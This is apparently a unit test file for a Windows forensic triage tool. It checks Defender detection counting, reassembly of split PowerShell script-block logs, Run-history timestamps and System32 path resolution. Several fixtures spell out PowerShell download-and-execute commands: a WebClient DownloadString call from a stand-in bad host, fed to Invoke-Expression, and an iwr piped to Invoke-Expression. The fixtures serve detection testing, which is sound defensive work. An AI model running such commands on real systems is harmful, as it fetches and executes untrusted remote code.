"""Windows records in the traces module: Defender detection counts, PowerShell
script blocks split into parts, the Win+R history time, where PowerShell is
started from, and which folders the download-origin check walks.

Changes contributed by malnwaihi (pull request #52)."""
import os
import sys
import types
import unittest
from unittest.mock import patch

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from zbtriage.modules import traces  # noqa: E402
from zbtriage.result import EV_COMMAND  # noqa: E402
from test_traces import BAD, DEF, PSL, run  # noqa: E402


class TestDefenderCounts(unittest.TestCase):
    def test_a_detection_and_its_action_are_one_find(self):
        rows = [
            {"Id": 1117, "Time": "2026-10-18T01:02:23",
             "Data": {"Threat Name": "Trojan:Win32/Fixture", "Action Name": "Quarantine"}},
            {"Id": 1116, "Time": "2026-10-18T01:02:22",
             "Data": {"Threat Name": "Trojan:Win32/Fixture"}},
        ]
        r = run(events={DEF: rows})
        lead = [l.what for l in r.leads if "different threat" in l.what][0]
        self.assertIn("'Trojan:Win32/Fixture' x1", lead)
        self.assertIn("Quarantine", lead)

    def test_an_action_record_alone_still_counts_once(self):
        rows = [{"Id": 1117, "Time": "2026-10-18T01:02:23",
                 "Data": {"Threat Name": "Trojan:Win32/Fixture", "Action Name": "Remove"}}]
        r = run(events={DEF: rows})
        lead = [l.what for l in r.leads if "different threat" in l.what][0]
        self.assertIn("'Trojan:Win32/Fixture' x1", lead)

    def test_ranking_follows_detections_not_records(self):
        rows = []
        for n in range(2):          # two detections of A, each with its action record
            rows += [{"Id": 1117, "Time": "2026-10-18T01:0{}:01".format(n), "Data": {"Threat Name": "A"}},
                     {"Id": 1116, "Time": "2026-10-18T01:0{}:00".format(n), "Data": {"Threat Name": "A"}}]
        rows += [{"Id": 1116, "Time": "2026-10-17T01:00:0{}".format(n), "Data": {"Threat Name": "B"}}
                 for n in range(3)]  # three detections of B, no action records
        r = run(events={DEF: rows})
        lead = [l.what for l in r.leads if "different threat" in l.what][0]
        self.assertIn("'B' x3; 'A' x2", lead)


def _part(number, total, text, block="blk-1"):
    return {"Id": 4104, "Time": "2026-10-22T18:00:0{}".format(number),
            "Data": {"p0": str(number), "p1": str(total), "p2": text, "p3": block, "p4": ""}}


class TestPowerShellParts(unittest.TestCase):
    def test_parts_go_back_in_their_numbered_order(self):
        url = "https://{}/a".format(BAD)
        rows = [_part(3, 3, "'); Invoke-Expression $c"),
                _part(1, 3, "$c = (New-Object Net.WebClient).Down"),
                _part(2, 3, "loadString('" + url)]
        r = run(events={PSL: rows})
        self.assertEqual([(h.indicator, h.evidence) for h in r.hits], [(BAD, EV_COMMAND)])
        self.assertEqual(len(r.leads), 1)
        self.assertIn("DownloadString('" + url, r.leads[0].what)

    def test_a_name_cut_across_two_parts_is_found(self):
        half = len(BAD) // 2
        rows = [_part(2, 2, BAD[half:] + "/x')"), _part(1, 2, "iwr ('https://" + BAD[:half])]
        r = run(events={PSL: rows})
        self.assertEqual([h.indicator for h in r.hits], [BAD])

    def test_a_command_cut_across_two_parts_is_a_lead(self):
        rows = [_part(2, 2, "pression (iwr 'https://ordinary.example/s')"),
                _part(1, 2, "Invoke-Ex")]
        r = run(events={PSL: rows})
        self.assertEqual(len(r.leads), 1)
        self.assertIn("downloaded and ran", r.leads[0].what)


def _fake_winreg(values, last_write):
    """A stand-in for the registry module holding one Win+R history key."""
    class Key:
        def __enter__(self):
            return self

        def __exit__(self, *exc):
            return False

    items = list(values.items())

    def enum_value(_key, i):
        if i >= len(items):
            raise OSError("no more data")
        return items[i][0], items[i][1], 1

    return types.SimpleNamespace(HKEY_CURRENT_USER=1, OpenKey=lambda *a: Key(),
                                 EnumValue=enum_value,
                                 QueryInfoKey=lambda _key: (0, len(items), last_write))


class TestRunHistoryTime(unittest.TestCase):
    def test_a_damaged_key_time_keeps_the_history(self):
        history = {"a": "cmd\1", "MRUList": "a"}
        for last_write in (2 ** 63 - 1, 1):    # past the year 9999; before 1970
            with patch.dict(sys.modules, {"winreg": _fake_winreg(history, last_write)}):
                values, newest, err = traces._tr_read_runmru()
            self.assertEqual((values, err), (history, ""), last_write)
            self.assertIsInstance(newest, str)

    def test_an_ordinary_key_time_is_read(self):
        ft = (13_400_000_000 * 10_000_000)       # a FILETIME in 2025
        with patch.dict(sys.modules, {"winreg": _fake_winreg({"MRUList": ""}, ft)}):
            _values, newest, _err = traces._tr_read_runmru()
        self.assertTrue(newest.startswith("202"), newest)


class TestSystemFolder(unittest.TestCase):
    """PowerShell is started from the folder Windows reports, never from a
    folder named by %SystemRoot%, which the account can set for itself."""

    @unittest.skipUnless(sys.platform == "win32", "Windows system call")
    def test_a_redirected_variable_is_not_followed(self):
        from zbtriage import localpaths
        real = localpaths.windows_system32()
        with patch.dict(os.environ, {"SystemRoot": r"C:\Users\Public\fake-windows"}):
            self.assertEqual(localpaths.windows_system32(), real)
        self.assertNotIn("fake-windows", real.lower())
        self.assertTrue(os.path.isfile(os.path.join(real, "kernel32.dll")))

    @unittest.skipUnless(sys.platform == "win32", "Windows system call")
    def test_the_variable_is_only_a_fallback_when_the_call_fails(self):
        import ctypes
        from zbtriage import localpaths
        with patch.object(ctypes.windll.kernel32, "GetSystemDirectoryW", lambda buf, size: 0), \
                patch.dict(os.environ, {"SystemRoot": r"C:\Fallback"}):
            self.assertEqual(localpaths.windows_system32(), os.path.join(r"C:\Fallback", "System32"))

    def test_both_launchers_use_it(self):
        from zbtriage import localpaths
        from zbtriage.modules import host
        system32 = localpaths.windows_system32()
        for exe, cwd in ((host._PS_EXE, host._PS_CWD), (traces._TR_PS_EXE, traces._TR_PS_CWD)):
            self.assertEqual(exe, os.path.join(system32, "WindowsPowerShell", "v1.0", "powershell.exe"))
            self.assertEqual(cwd, os.path.dirname(system32))
        self.assertEqual(host.powershell_env()["PSModulePath"],
                         os.path.join(system32, "WindowsPowerShell", "v1.0", "Modules"))
